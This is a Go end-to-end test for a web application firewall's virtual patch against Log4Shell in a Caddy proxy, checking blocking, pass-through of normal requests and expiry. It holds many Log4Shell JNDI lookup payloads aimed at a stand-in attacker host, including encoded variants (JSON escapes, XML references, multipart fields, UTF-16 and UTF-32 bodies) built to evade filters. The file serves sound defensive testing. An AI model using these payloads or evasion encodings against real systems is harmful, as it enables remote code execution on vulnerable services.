//go:build waf_real_caddy

// A virtual patch against the Caddy release asset (#4112): the patch handler
// loads, blocks the exploit whatever the tenant policy, passes a normal
// request, and is gone once it expires. Run by
// .github/workflows/waf-caddy-e2e.yml with WAF_CADDY_BIN.

package app

import (
	"encoding/binary"
	"net/http"
	"strings"
	"testing"
	"time"

	"github.com/footprintai/containarium/internal/caddytest"
)

const jsonLookup = `{"name":"${jndi:ldap://attacker.example/a}"}`

// wideBody re-encodes ASCII s as UTF-16 (width 2) or UTF-32 (width 4), with a
// byte order mark when bom is set.
func wideBody(s string, width int, bigEndian, bom bool) string {
	if bom {
		s = string(rune(0xfeff)) + s
	}
	var b []byte
	for _, r := range s {
		unit := make([]byte, 4)
		if bigEndian {
			binary.BigEndian.PutUint32(unit, uint32(r))
			unit = unit[4-width:]
		} else {
			binary.LittleEndian.PutUint32(unit, uint32(r))
			unit = unit[:width]
		}
		b = append(b, unit...)
	}
	return string(b)
}

func TestWAFRealCaddy_VirtualPatch(t *testing.T) {
	const patched, neighbour = "patched.waf.test", "neighbour.waf.test"
	c := caddytest.Start(t, "WAF_CADDY_BIN", patched, neighbour)
	ip, port, hits := caddytest.Backend(t)

	src := &patchedWAF{staticWAF: staticWAF{def: RouteWAF{Tenant: "acme"}}, block: true,
		patches: map[string][]IngressPatch{patched: {log4shellPatch("p1", patchEpoch.Add(time.Hour))}}}
	p := NewProxyManager(c.AdminURL, "waf.test").OfferWAF()
	p.SetIngressWAFSource(src)
	now := patchEpoch
	withClock(p, &now)
	job := NewRouteSyncJob(nil, p, 0)
	routes := []*RouteRecord{dbRoute(patched, ip, port, RouteProtocolHTTP), dbRoute(neighbour, ip, port, RouteProtocolHTTP)}
	sync := func(step string) {
		t.Helper()
		if err := job.syncHTTPRoutes(routes); err != nil {
			t.Fatalf("%s: sync: %v", step, err)
		}
		if o, ok := patchOutcomeFor(t, p, patched); ok && !o.Applied {
			t.Fatalf("%s: patch not applied: %s", step, o.Reason)
		}
	}
	jsonExploit := caddytest.Request(patched, "POST", "application/json", `{"name":"${jndi:ldap://attacker.example/a}"}`)
	// Encoded forms the application decodes before Log4j sees the string;
	// each got through before the rule decoded them (#4118 review).
	bs := string(rune(0x5c))
	multipart := strings.ReplaceAll("--XX\nContent-Disposition: form-data; name=\"f\"; filename=\"FILENAME\"\nContent-Type: text/plain\n\nCONTENT\n--XX--\n", "\n", "\r\n")
	encoded := []struct{ name, contentType, body string }{
		{"JSON-escaped dollar", "application/json", `{"name":"` + bs + `u0024{jndi:ldap://attacker.example/a}"}`},
		{"JSON-escaped letter", "application/json", `{"name":"${` + bs + `u006andi:ldap://attacker.example/a}"}`},
		{"XML character reference", "application/xml", `<a>&#36;{jndi:ldap://attacker.example/a}</a>`},
		{"multipart file name", "multipart/form-data; boundary=XX",
			strings.NewReplacer("FILENAME", "${jndi:ldap://attacker.example/a}", "CONTENT", "hello").Replace(multipart)},
		{"multipart file content", "multipart/form-data; boundary=XX",
			strings.NewReplacer("FILENAME", "a.txt", "CONTENT", "${jndi:ldap://attacker.example/a}").Replace(multipart)},
		// Whole-body re-encodings JSON and XML parsers decode on their own
		// (#4118 re-review): all reached the backend before t:removeNulls.
		{"UTF-16LE JSON, no BOM or charset", "application/json", wideBody(jsonLookup, 2, false, false)},
		{"UTF-16BE JSON with a BOM", "application/json; charset=utf-16", wideBody(jsonLookup, 2, true, true)},
		{"UTF-32BE JSON", "application/json", wideBody(jsonLookup, 4, true, false)},
		{"UTF-16 XML", "application/xml",
			wideBody(`<?xml version="1.0" encoding="UTF-16"?><a>${jndi:ldap://attacker.example/a}</a>`, 2, false, true)},
	}

	for _, tenant := range []struct {
		name string
		rw   RouteWAF
	}{
		{"tenant OFF", RouteWAF{Tenant: "acme"}},
		{"tenant DETECT", optedIn("acme", IngressWAFPolicy{})},
	} {
		src.def = tenant.rw
		sync(tenant.name)
		c.Expect(t, hits, tenant.name+", Log4Shell", patched, caddytest.Log4Shell(t, patched), http.StatusForbidden, false)
		c.Expect(t, hits, tenant.name+", Log4Shell in a JSON body", patched, jsonExploit, http.StatusForbidden, false)
		for _, e := range encoded {
			c.Expect(t, hits, tenant.name+", Log4Shell as "+e.name, patched,
				caddytest.Request(patched, "POST", e.contentType, e.body), http.StatusForbidden, false)
		}
		c.Expect(t, hits, tenant.name+", JSON body with an ordinary escape", patched,
			caddytest.Request(patched, "POST", "application/json", `{"price":"`+bs+`u00245"}`), http.StatusOK, true)
		c.Expect(t, hits, tenant.name+", UTF-16 JSON with a template", patched,
			caddytest.Request(patched, "POST", "application/json; charset=utf-16",
				wideBody(`{"greeting":"hello ${name}, see ${url}"}`, 2, false, true)), http.StatusOK, true)
		c.Expect(t, hits, tenant.name+", plain GET", patched, caddytest.Request(patched, "GET", "", ""), http.StatusOK, true)
		c.Expect(t, hits, tenant.name+", Log4Shell to an unpatched host", neighbour, caddytest.Log4Shell(t, neighbour), http.StatusOK, true)
	}

	// Expired: nothing removed it from the source, and the exploit's bytes
	// reach the server again.
	src.def = RouteWAF{Tenant: "acme"}
	now = patchEpoch.Add(time.Hour)
	sync("expired")
	if _, ok := patchOutcomeFor(t, p, patched); ok {
		t.Error("an expired patch is reported")
	}
	c.Expect(t, hits, "expired, Log4Shell", patched, caddytest.Log4Shell(t, patched), http.StatusOK, true)
	c.Expect(t, hits, "expired, plain GET", patched, caddytest.Request(patched, "GET", "", ""), http.StatusOK, true)
}
